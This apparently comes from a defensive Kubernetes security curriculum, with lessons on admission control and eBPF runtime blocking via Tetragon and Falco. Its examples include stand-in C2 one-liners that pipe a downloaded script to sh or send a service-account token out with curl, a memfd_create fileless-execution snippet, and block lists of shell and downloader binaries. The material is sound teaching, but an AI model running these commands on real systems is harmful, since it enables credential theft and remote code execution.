          "`pod-security.kubernetes.io/audit-violations` annotations, denied or suspicious `create` requests for `privileged: true` or `hostPath`, anomalous `pods/exec` or `secrets` `list` calls from workload ServiceAccounts, and `ClusterRoleBinding` creations granting `cluster-admin` or wildcard `*` verbs.",
        example:
          "K8s Audit JSON logs `verb: \"create\", objectRef.resource: \"pods\", responseStatus.code: 403, annotations[\"pod-security.kubernetes.io/audit-violations\"]: \"privileged (container \\\"worker\\\" must not set securityContext.privileged=true)\"`.",
      },
      {
        source: "CNI NetworkPolicy Flow Logs (Cilium Hubble / Calico Flow Logs)",
        signal:
          "`DROPPED` / `Policy denied` egress flows from workload pods attempting to reach node metadata (`169.254.169.254`), the Kubernetes API service (`443`), or unauthorized cross-namespace database ports.",
        example:
          "Hubble flow log emits `verdict: DROPPED, drop_reason: POLICY_DENIED, source: payments/payments-worker, destination: 169.254.169.254:80`.",
      },
      {
        source: "CIS Kubernetes & Cluster Posture Scanners (kube-bench / Kubescape)",
        signal:
          "Control-plane flag drift such as `--anonymous-auth=true`, missing `--encryption-provider-config` (KMS v2), `--peer-client-cert-auth=false` on etcd, or workload namespaces lacking `pod-security.kubernetes.io/enforce=restricted`.",
        example:
          "`kube-bench` outputs `[FAIL] 1.2.1 Ensure that the --anonymous-auth argument is set to false` and `[FAIL] 1.2.28 Ensure that the --encryption-provider-config argument is set as appropriate`.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Spin up a local `kind` or `k3s` cluster with Cilium CNI, verify that an unlabeled namespace allows privileged pods, auto-mounted tokens, and unrestricted cross-pod traffic, then apply Restricted PSA, token opt-out, and `NetworkPolicy` and re-audit with `kube-bench` and Kubescape.",
      tools: ["kube-bench", "Cilium / Calico", "Kubescape", "kubectl auth can-i"],
      verificationSteps: [
        "In an unlabeled sandbox namespace before hardening, confirm a test pod receives `/var/run/secrets/kubernetes.io/serviceaccount/token` and can reach a peer pod on an arbitrary port.",
        "Label the namespace `pod-security.kubernetes.io/enforce=restricted`, attempt to apply the privileged/`hostPath` `legacy-worker` Deployment, and verify the API server rejects it with a PodSecurity violation.",
        "Deploy the hardened `payments-worker` with `default-deny-all` + `allow-coredns-egress`, confirm `/var/run/secrets/kubernetes.io/serviceaccount/token` does not exist, DNS resolves, and unauthorized east-west `curl` times out.",
        "Run `kube-bench run --targets master,node,etcd` and verify zero critical control-plane flag failures remain.",
      ],
    },
    relatedIds: [68, 75, 77, 78],
  },
  {
    id: 77,
    slug: "77-kubernetes-admission-control-gatekeeper-kyverno",
    stageId: 5,
    title: "Kubernetes Admission Control & Policy-as-Code (OPA Gatekeeper / Kyverno)",
    type: "Defensive",
    difficulty: "Advanced",
    summary:
      "Intercept Kubernetes API requests before they reach etcd. Use OPA Gatekeeper, Kyverno, or the native CEL ValidatingAdmissionPolicy to block unsigned images, unapproved registries, mutable tags, and unsafe manifests.",
    mentalModel:
      "CI checks before a merge cannot stop a direct `kubectl apply`, a stolen CI token, or a Helm change made inside the cluster. Dynamic Admission Control sits in the Kubernetes API server path, between authentication and etcd persistence. Mutating webhooks normalize defaults first. Validating webhooks, or native in-process CEL (Common Expression Language) policies, then enforce rules that no workload can bypass before the object becomes cluster state.",
    instantExamples: {
      small:
        "A Kyverno or Gatekeeper rule rejects `kubectl apply` of `image: docker.io/library/nginx:latest` with `403 Forbidden: Image must be pinned by @sha256: from ghcr.io/corp/` before etcd persists it.",
      tricky:
        "Attaching `kubectl debug pod/payments-api --image=alpine:latest` creates an `ephemeralContainer` via `UPDATE pods/ephemeralcontainers`, bypassing admission rules that only inspect `CREATE` on `containers`.",
    },
    standards: [
      "Kubernetes Dynamic Admission Control Architecture",
      "NSA/CISA Kubernetes Hardening Guide",
      "SLSA / Sigstore Image Verification Standards",
      "CIS Kubernetes Benchmark 5.2 (Pod Security Policies / Admission)",
    ],
    subtopics: [
      {
        title: "Mutating vs. Validating Phases & Native CEL ValidatingAdmissionPolicy",
        explanation:
          "The API server executes MutatingAdmissionWebhooks sequentially before ValidatingAdmissionWebhooks and built-in Pod Security Admission. Native ValidatingAdmissionPolicy (CEL) runs directly inside kube-apiserver with zero webhook network latency or crash-loop risk for standard manifest checks.",
        keyMechanism:
          "API admission pipeline runs Schema -> Mutating Webhooks -> Object Schema Validation -> Validating Webhooks / CEL -> etcd.",
        example:
          "A native CEL `ValidatingAdmissionPolicy` evaluating `object.spec.containers.all(c, c.image.startsWith('ghcr.io/corp/'))` runs inside kube-apiserver in <1ms with zero external webhook pods to crash.",
      },
      {
        title: "OPA Gatekeeper ConstraintTemplates & Rego Logic",
        explanation:
          "OPA Gatekeeper separates reusable Rego policy logic (ConstraintTemplate) from parameterized cluster targets (Constraint). Rego excels at expressive cross-field checks and referential policies (such as ensuring unique Ingress hostnames across namespaces).",
        keyMechanism:
          "Gatekeeper syncs cluster resources into OPA cache and evaluates Rego violation rules against AdmissionReview JSON payloads.",
        example:
          "One `K8sUniqueIngressHost` `ConstraintTemplate` checks cached Ingress objects across all namespaces and denies a second team trying to claim `api.corp.test` in another namespace.",
      },
      {
        title: "Kyverno YAML-Native Policies & Image Signature Verification",
        explanation:
          "Kyverno expresses validation, mutation, resource generation (such as auto-creating NetworkPolicies on new namespaces), and Sigstore Cosign signature/attestation verification in declarative Kubernetes YAML without requiring a separate policy language.",
        keyMechanism:
          "Kyverno verifies image digests against Fulcio/Rekor or public keys during AdmissionReview and mutates tags to resolved sha256 digests.",
        example:
          "A Kyverno `verifyImages` rule checks Cosign keyless OIDC signatures in Rekor and mutates `ghcr.io/corp/api:v2` into `ghcr.io/corp/api@sha256:9e1c...` before Pod scheduling.",
      },
      {
        title: "Safe Audit-to-Enforce Rollouts & Webhook High Availability",
        explanation:
          "Always roll out new policies in Audit/Warn mode first so existing workloads are inventoried before turning on Enforce/Deny. Configure multi-replica webhook pods, PodDisruptionBudgets, and namespace exclusions for kube-system to avoid cluster lockouts.",
        keyMechanism:
          "Scoped namespaceSelector and objectSelector rules prevent webhooks from blocking control-plane recovery pods.",
        example:
          "Launching with `enforcementAction: dryrun` and excluding `kubernetes.io/metadata.name: kube-system` lets teams clean up 18 legacy workloads before flipping to `deny` without risking CoreDNS recovery.",
      },
    ],
    practicalExample: {
      title: "Blocking Mutable Tags and Unconfined Containers with OPA Gatekeeper Rego",
      scenario:
        "Without admission enforcement, a Helm chart accidentally deploys nginx:latest without resource limits or non-root settings, bypassing static CI scans via a manual hotfix.",
      vulnerableOrAttack: {
        language: "yaml",
        filename: "unvalidated-hotfix-deploy.yaml",
        code: `apiVersion: apps/v1
kind: Deployment
metadata:
  name: hotfix-proxy
  namespace: prod-web
spec:
  selector:
    matchLabels:
      app: hotfix-proxy
  template:
    metadata:
      labels:
        app: hotfix-proxy
    spec:
      containers:
        - name: proxy
          image: docker.io/library/nginx:latest
          # Missing sha256 digest, unapproved public registry, no resource limits, runs as root`,
        annotation:
          "A manual `kubectl apply` slips an unapproved public registry image using mutable `:latest` tag, missing resource limits, and root privileges straight into production.",
      },
      hardenedOrDefense: {
        language: "rego",
        filename: "k8s-require-hardened-image.rego",
        code: `package k8srequirehardenedimage

import rego.v1

violation contains {"msg": msg} if {
  some container in all_containers
  not startswith(container.image, "ghcr.io/corp/")
  msg := sprintf("Unapproved registry for %v: must pull from ghcr.io/corp/", [container.name])
}

violation contains {"msg": msg} if {
  some container in all_containers
  not regex.match("@sha256:[a-f0-9]{64}$", container.image)
  msg := sprintf("Image %v must be pinned by a 64-hex @sha256: digest", [container.image])
}

violation contains {"msg": msg} if {
  some container in all_containers
  not effective_non_root(container)
  msg := sprintf("Container %v must enforce runAsNonRoot: true (pod or container)", [container.name])
}

violation contains {"msg": msg} if {
  some container in all_containers
  not container.resources.limits.memory
  msg := sprintf("Container %v must define resources.limits.memory", [container.name])
}

effective_non_root(c) if {
  c.securityContext.runAsNonRoot == true
}

effective_non_root(c) if {
  pod_spec.securityContext.runAsNonRoot == true
  object.get(object.get(c, "securityContext", {}), "runAsNonRoot", true) != false
}

pod_spec := input.review.object.spec if {
  input.review.object.kind == "Pod"
} else := input.review.object.spec.jobTemplate.spec.template.spec if {
  input.review.object.kind == "CronJob"
} else := input.review.object.spec.template.spec

all_containers contains c if { some c in object.get(pod_spec, "containers", []) }
all_containers contains c if { some c in object.get(pod_spec, "initContainers", []) }
all_containers contains c if { some c in object.get(pod_spec, "ephemeralContainers", []) }`,
        annotation:
          "Rego v1 Gatekeeper policy inspects `containers`, `initContainers`, and `ephemeralContainers` across Pods, Deployments, and CronJobs; validates a full 64-hex `@sha256:` digest from `ghcr.io/corp/`; honors pod-level `runAsNonRoot: true` inheritance without false positives; and requires memory limits.",
      },
      walkthrough: [
        "Deploy the Gatekeeper `ConstraintTemplate` (or equivalent Kyverno `verifyImages` `ClusterPolicy`) in `enforcementAction: dryrun` / `Audit` mode first.",
        "Collect audit violations across existing namespaces and open PRs to pin digests, set non-root `securityContext` and resource limits, and sign images with Cosign.",
        "Switch `enforcementAction` to `deny` and add Sigstore Cosign verification (Kyverno `verifyImages`) so only CI-signed digests enter the cluster.",
        "Complement webhook checks with native Kubernetes `ValidatingAdmissionPolicy` (CEL) for ultra-low-latency structural rules.",
      ],
    },
    caveats: [
      {
        title: "Checking Only Pod Objects Breaks GitOps Silently at ReplicaSet Time",
        detail:
          "If an admission policy targets `Pod` instead of `Deployment`/`StatefulSet`/`CronJob`, the `Deployment` applies cleanly while the underlying `ReplicaSet` silently fails to create Pods.",
        example:
          "Argo CD shows the `Deployment` resource `Synced`, while `kubectl describe rs` reveals `Error creating: admission webhook denied the request` and zero pods ever start.",
      },
      {
        title: "External Cosign Registry Lookups Add Admission Latency",
        detail:
          "Verifying OCI image signatures over the network during every pod admission can time out API requests under registry blips; cache verified digest decisions briefly and size webhook timeouts carefully.",
        example:
          "When `ghcr.io` experiences a 6-second spike and Kyverno's webhook `timeoutSeconds: 5` expires, every pod rollout fails until registry signature caching and a 10s timeout are configured.",
      },
      {
        title: "Rego v1 Syntax Changes & CronJob Nested PodSpec Paths",
        detail:
          "OPA v1.0+ and modern Gatekeeper require `import rego.v1` keywords (`if`, `contains`, `in`), breaking older Rego v0 rules on upgrade; similarly, `CronJob` objects nest their pod spec under `spec.jobTemplate.spec.template.spec`, so policies inspecting only `spec.template.spec` silently skip scheduled jobs.",
        example:
          "A Rego rule checking only `input.review.object.spec.template.spec` blocks bad `Deployments` yet silently admits a `CronJob` running `alpine:latest` under `spec.jobTemplate.spec.template.spec`.",
      },
    ],
    edgeCases: [
      {
        title: "Kyverno vs. Gatekeeper Mutation Ordering & Re-Invocation",
        scenario:
          "When multiple mutating webhooks (such as a Kyverno registry-mirror mutator, a service-mesh sidecar injector, and Gatekeeper mutations) run in arbitrary order, a sidecar injected *after* a security mutator or validation pass can miss required `securityContext` fields or bypass a digest rewrite.",
        mitigation:
          "Use `reinvocationPolicy: IfNeeded` on mutating webhooks where order matters, validate all final pod containers (including `initContainers` and `ephemeralContainers`) in validating policies, and rely on Pod Security Admission (which executes after all mutating webhooks) as the final baseline backstop.",
        example:
          "Istio's mutating webhook runs after Kyverno's security mutator and injects an `istio-init` container without `runAsNonRoot: true`, failing Pod Security Admission unless `reinvocationPolicy: IfNeeded` is set.",
      },
      {
        title: "Webhook failurePolicy: Fail Causing Control-Plane Deadlock",
        scenario:
          "Setting `failurePolicy: Fail` globally without namespace exclusions can prevent CoreDNS, CNI pods, or the admission webhook's own replacement pods from scheduling after a node outage.",
        mitigation:
          "Always exclude `kube-system` and the policy engine's own namespace via `namespaceSelector`, run >=2 replicas across availability zones, and keep critical structural rules in native in-process CEL `ValidatingAdmissionPolicy`.",
        example:
          "After a node reboot, all 2 Gatekeeper pods are evicted; kube-apiserver calls Gatekeeper's `failurePolicy: Fail` webhook to admit the replacement Gatekeeper pod, deadlocking cluster recovery.",
      },
      {
        title: "Ephemeral Debug Containers Bypassing Deployment Checks",
        scenario:
          "An attacker or operator with `pods/ephemeralcontainers` update access attaches a privileged debug container to an already-running pod, bypassing creation-only Deployment rules.",
        mitigation:
          "Include `UPDATE` operations on `pods/ephemeralcontainers` in validating policies and restrict RBAC permissions for ephemeral containers in production.",
        example:
          "An operator with `pods/ephemeralcontainers` RBAC runs `kubectl debug pod/payments-api --profile=sysadmin --image=ubuntu:latest`, gaining privileged access inside a Restricted Deployment.",
      },
    ],
    detection: [
      {
        source: "Kubernetes API Server Audit Logs & Policy Engine Metrics",
        signal:
          "Spikes in `gatekeeper_violations` or `kyverno_policy_results_total{rule_result=\"fail\"}`, API audit `403` denials from admission webhooks, or unexpected policy transitions from `deny`/`Enforce` back to `dryrun`/`Audit`.",
        example:
          "Prometheus metric `kyverno_policy_results_total{policy=\"require-signed-images\",rule_result=\"fail\"}` increments alongside K8s audit `responseStatus.code: 403, message: \"admission webhook validate.kyverno.svc denied\"`.",
      },
      {
        source: "kube-apiserver Admission Webhook Prometheus Metrics",
        signal:
          "Rising `apiserver_admission_webhook_fail_open_count` (indicating webhook bypasses under failure), `apiserver_admission_webhook_admission_duration_seconds` approaching timeout, or webhook endpoint connection errors.",
        example:
          "Alert fires on `increase(apiserver_admission_webhook_fail_open_count{name=\"validation.gatekeeper.sh\"}[5m]) > 0`, showing manifests admitted unvalidated during a webhook outage.",
      },
      {
        source: "Kubernetes Control-Plane RBAC & Webhook Drift Audit",
        signal:
          "Any `delete` or `patch` against `ValidatingWebhookConfiguration`, `MutatingWebhookConfiguration`, `ValidatingAdmissionPolicy`, `ConstraintTemplate`, or Kyverno `ClusterPolicy` performed outside the designated GitOps controller ServiceAccount (ATT&CK T1562).",
        example:
          "K8s Audit logs `verb: \"delete\", objectRef.resource: \"validatingwebhookconfigurations\", objectRef.name: \"gatekeeper-validating-webhook-configuration\", user.username: \"ops-temp\"`.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Install Kyverno or OPA Gatekeeper on a local `kind` cluster, verify that an unapproved `:latest` Deployment applies cleanly prior to policy enforcement, then enforce the Rego v1 / Kyverno policy requiring `ghcr.io/corp/` 64-hex `@sha256:` digests, non-root execution, and memory limits.",
      tools: ["OPA Gatekeeper", "Kyverno", "Kubernetes ValidatingAdmissionPolicy (CEL)", "Cosign"],
      verificationSteps: [
        "In `dryrun` / `Audit` mode, apply `unvalidated-hotfix-deploy.yaml` with `kubectl apply --dry-run=server` and confirm the API server accepts it while recording registry, digest, `runAsNonRoot`, and memory-limit audit violations.",
        "Switch the constraint to `enforcementAction: deny`, re-run `kubectl apply --dry-run=server` on the `:latest` Deployment, and verify rejection with the exact policy violation messages.",
        "Attempt to attach an unapproved `:latest` `initContainer` or `ephemeralContainer` (`kubectl debug`) and confirm the validating rule evaluates and blocks it.",
        "Inspect the `ValidatingWebhookConfiguration` and webhook Deployment to confirm `kube-system` is excluded via `namespaceSelector` and >=2 healthy replicas are running.",
      ],
    },
    relatedIds: [75, 76, 87, 89],
  },
  {
    id: 78,
    slug: "78-ebpf-kernel-runtime-security-tetragon-falco",
    stageId: 5,
    title: "eBPF Kernel Runtime Security & Observability (Cilium Tetragon / Falco)",
    type: "Defensive",
    difficulty: "Expert",
    summary:
      "Run verifier-safe eBPF programs inside the Linux kernel. Observe system calls, file opens, and sockets with container context. Block zero-days, reverse shells, and container escapes at the moment they happen.",
    mentalModel:
      "Image scans and admission controllers check static files at startup. They see nothing after a running service hits memory corruption, deserialization RCE, or credential theft. eBPF (extended Berkeley Packet Filter) loads sandboxed bytecode into Linux kernel tracepoints, kprobes, and BPF_LSM hooks. It records every execve, openat, and tcp_connect with the exact pod and namespace. An unprivileged container process cannot unhook kernel probes the way it can unhook user-space LD_PRELOAD tools. BPF_LSM can even reject a system call before it finishes.",
    instantExamples: {
      small:
        "A Tetragon `TracingPolicyNamespaced` hooking `security_bprm_check` sends in-kernel `Sigkill` the instant an RCE payload inside `payments/payments-api` invokes `/bin/sh` or reads `/etc/shadow`.",
      tricky:
        "Loading an ELF binary into anonymous memory via `memfd_create(\"\")` + `execveat(fd, \"\", ...)` executes fileless code with path `memfd:` that slips past naive `/tmp` or `/bin/sh` filename-only rules.",
    },
    standards: [
      "MITRE ATT&CK Containers & Linux Matrices",
      "MITRE D3FEND D3-SPP / D3-FA (Process & File Monitoring)",
      "Linux Kernel BPF_LSM & CO-RE (BTF) Architecture",
      "Cloud Native Computing Foundation (CNCF) Falco / Cilium Tetragon",
    ],
    subtopics: [
      {
        title: "eBPF Verifier Guarantees, Tracepoints, Kprobes & BPF_LSM",
        explanation:
          "Before loading eBPF bytecode, the Linux kernel verifier statically proves bounded loops, valid pointer arithmetic, and no kernel memory corruption. Tracepoints/kprobes provide stable observation hooks, while BPF_LSM hooks (Linux 5.7+) permit synchronous allow/deny return codes.",
        keyMechanism:
          "CO-RE (Compile Once - Run Everywhere) uses kernel BTF (/sys/kernel/btf/vmlinux) to relocate struct offsets safely across kernel versions.",
        example:
          "The kernel verifier rejects an eBPF program with an unbounded `while` loop at `bpf(BPF_PROG_LOAD)` time, while a verified CO-RE program uses `/sys/kernel/btf/vmlinux` to read `task_struct` offsets across 5.15 and 6.8 kernels.",
      },
      {
        title: "Behavioral Threat Detection with Falco Rules",
        explanation:
          "Falco consumes kernel syscall events via its modern eBPF driver, enriches them with container/Kubernetes metadata, and fires alerts on behavioral anomalies: interactive shells spawned inside containers, writes beneath /etc or /bin, or unexpected outbound C2 connects.",
        keyMechanism:
          "Streaming syscall filter rules evaluate process lineage (proc.pname, proc.cmdline) and container context in near real time.",
        example:
          "A Falco rule matching `spawned_process and container and proc.name in (sh, bash) and proc.pname = \"payments-api\"` alerts within milliseconds when a Go binary forks an interactive shell.",
      },
      {
        title: "Synchronous In-Kernel Blocking with Cilium Tetragon",
        explanation:
          "Cilium Tetragon TracingPolicies attach directly to kernel functions and LSM hooks, enabling synchronous enforcement actions (Sigkill, Override return values) directly inside kernel space without waiting for a user-space daemon round trip.",
        keyMechanism:
          "In-kernel map lookups compare syscall arguments against pod selectors and issue bpf_send_signal(SIGKILL) before the malicious binary executes.",
        example:
          "When a pod calls `open(\"/etc/shadow\", O_RDONLY)`, Tetragon's `security_file_open` hook runs `bpf_send_signal(SIGKILL)` inside kernel context before `openat` returns a readable file descriptor.",
      },
      {
        title: "Container-Aware Telemetry Enrichment & SIEM Integration",
        explanation:
          "Raw host PIDs lose meaning across ephemeral pods; eBPF security agents correlate cgroup IDs and mount namespaces with Kubelet/CRI metadata so every alert carries exact Pod, Namespace, Image Digest, and parent process lineage into SIEMs.",
        keyMechanism:
          "Kernel cgroup_id maps directly to containerd/CRI-O pod metadata caches maintained by the node DaemonSet.",
        example:
          "Instead of a bare `pid=29411`, Tetragon resolves `cgroup_id` to `namespace=payments pod=payments-api-7d9f image=ghcr.io/corp/payments-api@sha256:6b2a...` and links parent `payments-api` -> child `/bin/sh`.",
      },
    ],
    practicalExample: {
      title: "Synchronous Container Shell & Credential File Blocking via Cilium Tetragon",
      scenario:
        "An RCE flaw inside a production Go API pod tries to spawn /bin/sh and read /etc/shadow or Kubernetes host credentials. User-space polling misses fast commands; a Tetragon TracingPolicy stops the exploit synchronously in-kernel.",
      vulnerableOrAttack: {
        language: "yaml",
        filename: "no-runtime-visibility-pod.yaml",
        code: `apiVersion: v1
kind: Pod
metadata:
  name: payments-api
  namespace: payments
spec:
  # No Tetragon TracingPolicy or Falco eBPF sensor deployed in this namespace:
  # Post-RCE one-liner executes in <50ms with zero pod-attributed syscall lineage:
  #   /bin/sh -c "cat /etc/shadow; curl -s http://c2.example/p | sh"
  containers:
    - name: api
      image: ghcr.io/corp/payments-api@sha256:6b2a3c4d5e6f7a8b9c0d1e2f3a4b5c6d7e8f9a0b1c2d3e4f5a6b7c8d9e0f1a2b`,
        annotation:
          "Without eBPF runtime sensors or `TracingPolicy` enforcement, short-lived post-exploitation shells and sensitive file reads complete in milliseconds before user-space scanners or container log scrapers notice.",
      },
      hardenedOrDefense: {
        language: "yaml",
        filename: "tetragon-block-shell-and-shadow.yaml",
        code: `apiVersion: cilium.io/v1alpha1
kind: TracingPolicyNamespaced
metadata:
  name: block-prod-shells-and-shadow
  namespace: payments
spec:
  kprobes:
    - call: "security_bprm_check"
      syscall: false
      args:
        - index: 0
          type: "linux_binprm"
      selectors:
        - matchArgs:
            - index: 0
              operator: "Postfix"
              values: ["/sh", "/bash", "/dash", "/curl", "/wget"]
          matchActions:
            - action: Sigkill
    - call: "security_file_open"
      syscall: false
      args:
        - index: 0
          type: "file"
      selectors:
        - matchArgs:
            - index: 0
              operator: "Equal"
              values: ["/etc/shadow", "/etc/sudoers"]
          matchActions:
            - action: Sigkill`,
        annotation:
          "Hooks `security_bprm_check` and `security_file_open` via kprobes in-kernel and issues synchronous `Sigkill` (`bpf_send_signal`) before unapproved shells or `/etc/shadow` opens return to user space; on kernels with `bpf` active in `/sys/kernel/security/lsm`, `lsmhooks` with `Override` can return `-EPERM` without terminating benign threads.",
      },
      walkthrough: [
        "Verify worker node kernels run Linux 5.15+ with `CONFIG_DEBUG_INFO_BTF=y` (required for CO-RE kprobes/Sigkill) and, if using `lsmhooks` `Override`, verify `CONFIG_BPF_LSM=y` AND `bpf` listed in `/sys/kernel/security/lsm`.",
        "Deploy Falco (for broad SIEM detection) or Cilium Tetragon in audit/Post mode to establish baseline process trees for each microservice.",
        "Enable namespaced `TracingPolicyNamespaced` rules with `Sigkill` (or `lsmhooks` `Override`) on shell/downloader binaries and sensitive host paths inside distroless or static application namespaces.",
        "Stream JSON telemetry events with pod/namespace/image metadata to your SIEM/CDR pipeline (Stage 8 #98).",
      ],
    },
    caveats: [
      {
        title: "Hooking Broad Tracepoints Without In-Kernel Filtering Overloads Nodes",
        detail:
          "Capturing every `read`/`write` or `openat` syscall across noisy logging/database pods generates gigabytes of events per minute; filter tightly by process, path prefix, or pod namespace inside eBPF maps before emitting to user space.",
        example:
          "Attaching an unfiltered `sys_enter_openat` probe on an Elasticsearch node emits 200,000 events/sec to user space, burning 3 CPU cores and dropping security events.",
      },
      {
        title: "User-Space Kill Signals Lose Races Against Fast One-Liner Exploits",
        detail:
          "Relying on a user-space daemon to read an alert and send `SIGKILL` leaves a multi-millisecond race window where a payload can already exfiltrate secrets; use in-kernel Tetragon `Sigkill` or `BPF_LSM` `Override` actions for synchronous blocking.",
        example:
          "A user-space Falco response webhook takes 150ms to call `kubectl delete pod`, plenty of time for `/bin/sh -c \"cat /var/run/secrets/... | curl -d @- https://c2.test\"` to complete in 30ms.",
      },
      {
        title: "CONFIG_BPF_LSM=y Without bpf in /sys/kernel/security/lsm Breaks lsmhooks",
        detail:
          "Many Linux distributions compile `CONFIG_BPF_LSM=y` into the kernel yet omit `bpf` from the default `lsm=` boot parameter; Tetragon `lsmhooks` policies fail to attach unless `grep -w bpf /sys/kernel/security/lsm` succeeds (use `kprobes` + `Sigkill` where boot parameters cannot be changed).",
        example:
          "`grep CONFIG_BPF_LSM /boot/config-$(uname -r)` shows `=y`, yet `cat /sys/kernel/security/lsm` outputs `lockdown,capability,yama,apparmor` (missing `bpf`), causing Tetragon `lsmhooks` policies to fail to load.",
      },
    ],
    edgeCases: [
      {
        title: "eBPF Ring Buffer (ringbuf) Drops Under Telemetry Burst",
        scenario:
          "During a container fork bomb, massive compilation job, or traffic spike, kernel eBPF hooks produce events faster than the user-space Falco or Tetragon collector drains the shared BPF `ringbuf`, silently dropping critical intrusion events.",
        mitigation:
          "Perform aggressive pre-filtering inside eBPF programs before `bpf_ringbuf_output`, increase ringbuf sizes, alert on Prometheus ringbuf-drop metrics, and enforce critical blocks synchronously in-kernel so prevention does not rely on ringbuf delivery.",
        example:
          "An attacker triggers a 500-process `fork` storm inside a compromised pod to overflow the eBPF `ringbuf` and hide a concurrent `curl` exfiltration event from user-space Falco logs.",
      },
      {
        title: "Execve Argument Spoofing or Syscall Obfuscation via memfd_create",
        scenario:
          "Attackers load an ELF payload into anonymous RAM using `memfd_create()` and execute it via `execveat()` on the file descriptor, bypassing naive filename-only path checks.",
        mitigation:
          "Monitor `memfd_create` and anonymous/unlinked binary execution (`proc.exepath` starting with `memfd:` or deleted paths) and block `memfd_create` via seccomp where unused.",
        example:
          "A Python one-liner calls `fd = os.memfd_create('kworker'); os.write(fd, elf_bytes); os.execve(f'/proc/self/fd/{fd}', ['[kworker/0:1]'], {})`, spoofing `argv[0]` as a kernel thread and avoiding disk paths.",
      },
      {
        title: "Kernel BTF / BPF_LSM Missing on Older Managed Node AMIs",
        scenario:
          "Mixed node pools running older Linux 4.x/5.4 kernels lack `/sys/kernel/btf/vmlinux` or active `bpf` LSM support, causing Tetragon `TracingPolicy` enforcement hooks to fail on those nodes while succeeding elsewhere.",
        mitigation:
          "Enforce node OS baselines (Linux 5.15+/6.x with BTF and `bpf` in `/sys/kernel/security/lsm`) via node-pool health checks and alert on DaemonSet policy load failures at startup.",
        example:
          "A cluster upgrade leaves two legacy Amazon Linux 2 (kernel `5.4`) nodes in the pool where `/sys/kernel/btf/vmlinux` is absent, silently leaving pods scheduled on those two nodes unprotected.",
      },
    ],
    detection: [
      {
        source: "Cilium Tetragon JSON Event Stream (tetra / SIEM)",
        signal:
          "`process_kprobe` or `process_lsm` events carrying `action: \"KPROBE_ACTION_SIGKILL\"` or `\"LSM_ACTION_OVERRIDE\"` with `k8s.namespace`, `k8s.pod_name`, container image digest, binary path, and full parent `process_exec` ancestry.",
        example:
          "Tetragon JSON emits `{\"process_kprobe\":{\"process\":{\"pod\":{\"namespace\":\"payments\",\"name\":\"payments-api\"},\"binary\":\"/bin/sh\"},\"function_name\":\"security_bprm_check\",\"action\":\"KPROBE_ACTION_SIGKILL\"}}`.",
      },
      {
        source: "Falco eBPF Driver Alerts (Falcosidekick -> SIEM)",
        signal:
          "High-priority detections for `Terminal shell in container`, `Read sensitive file untrusted`, `Contact K8S API Server From Container`, or `Fileless execution via memfd_create` correlated with container image and pod metadata.",
        example:
          "Falco alert: `Critical Fileless execution via memfd_create (pod=payments-api ns=payments proc=python3 exepath=memfd:kworker cmdline=[kworker/0:1])`.",
      },
      {
        source: "eBPF Collector Health & Tamper Telemetry (Prometheus / K8s Audit)",
        signal:
          "Non-zero ringbuf drop counters (`tetragon_ringbuf_errors_total`, `tetragon_ringbuf_lost_total`, or Falco drop counters), `delete`/`patch` on `TracingPolicy`/`TracingPolicyNamespaced` outside GitOps controllers, or Tetragon/Falco DaemonSet pods missing on any `Ready` node.",
        example:
          "Prometheus alerts on `rate(tetragon_ringbuf_lost_total[5m]) > 0` or K8s audit records `verb: \"delete\", objectRef.resource: \"tracingpoliciesnamespaced\", objectRef.name: \"block-prod-shells-and-shadow\"`.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Install Cilium Tetragon or Falco on a local `kind` cluster, confirm a test pod can spawn `/bin/sh` freely before policy enforcement, then apply `TracingPolicyNamespaced` and observe both pod-attributed JSON telemetry and synchronous `Sigkill` blocking.",
      tools: ["Cilium Tetragon (tetra CLI)", "Falco", "bpftool", "Prometheus"],
      verificationSteps: [
        "Before applying the `TracingPolicyNamespaced`, exec `/bin/sh -c \"cat /etc/hostname\"` inside a lab pod in the `payments` namespace and confirm it runs unblocked.",
        "Apply `tetragon-block-shell-and-shadow.yaml`, run `tetra getevents -o compact` while attempting `/bin/sh` or `cat /etc/shadow` in the test pod, and verify pod name, namespace, binary, and synchronous `Sigkill` termination appear.",
        "Inspect `bpftool prog show` (and `cat /sys/kernel/security/lsm` if testing `lsmhooks`) on the node to confirm eBPF programs attach cleanly with zero verifier errors.",
        "Check Tetragon/Falco Prometheus drop counters (`tetragon_ringbuf_errors_total` / `tetragon_ringbuf_lost_total` or Falco `drops`) under synthetic load to confirm zero lost telemetry events.",
      ],
    },
    relatedIds: [68, 76, 98, 99],
  },
  {
    id: 79,
    slug: "79-strong-workload-sandboxing-gvisor-firecracker-kata",
    stageId: 5,
    title: "Strong Workload Sandboxing (gVisor & Firecracker / Kata MicroVMs)",
    type: "Defensive",
    difficulty: "Expert",
    summary:
      "Isolate untrusted, multi-tenant, or AI-generated code beyond shared-kernel Docker containers by intercepting syscalls in a user-space kernel (gVisor) or running dedicated per-workload KVM guest kernels (Firecracker / Kata Containers).",
    mentalModel:
      "Standard OCI containers (`runc`) share one host Linux kernel across every container on a node; namespaces and seccomp shrink the interface, but a single unpatched kernel privilege escalation compromises every co-located tenant. Strong workload sandboxing introduces a second independent kernel boundary: gVisor replaces the host syscall surface with a memory-safe Go user-space kernel (Sentry) constrained to roughly 50-70 tightly filtered host syscalls, while Firecracker and Kata Containers boot a dedicated Linux kernel per pod inside hardware KVM virtualization with stripped-down Rust VMM device emulation.",
    instantExamples: {
      small:
        "Adding `runtimeClassName: gvisor` routes an untrusted Python pod through `runsc`'s Go user-space kernel, so `dmesg` prints gVisor's simulated boot banner and a host `nf_tables` kernel zero-day cannot reach the host Linux kernel.",
      tricky:
        "Even inside a KVM Firecracker microVM, an unblocked outbound proxy or missing `NetworkPolicy` lets untrusted AI-generated code hit `http://169.254.169.254` or internal `10.0.0.0/8` services over the network.",
    },
    standards: [
      "NIST SP 800-190 (Workload Isolation Tiers)",
      "Kubernetes RuntimeClass Specification",
      "OWASP Agentic Applications ASI05 (Unexpected Code Execution)",
      "CWE-653 (Improper Isolation or Compartmentalization)",
    ],
    subtopics: [
      {
        title: "Shared-Kernel Limits vs. Defense-in-Depth Sandbox Tiers",
        explanation:
          "`runc` containers rely on a single 30M-line C kernel for process isolation. Multi-tenant SaaS, untrusted webhooks, CI build runners, and LLM code-execution sandboxes require stronger kernel boundaries to contain zero-day container escapes.",
        keyMechanism:
          "Kubernetes `RuntimeClass` routes sensitive pods to `runsc` (gVisor) or `kata-fc` (Kata/Firecracker) on the same cluster.",
        example:
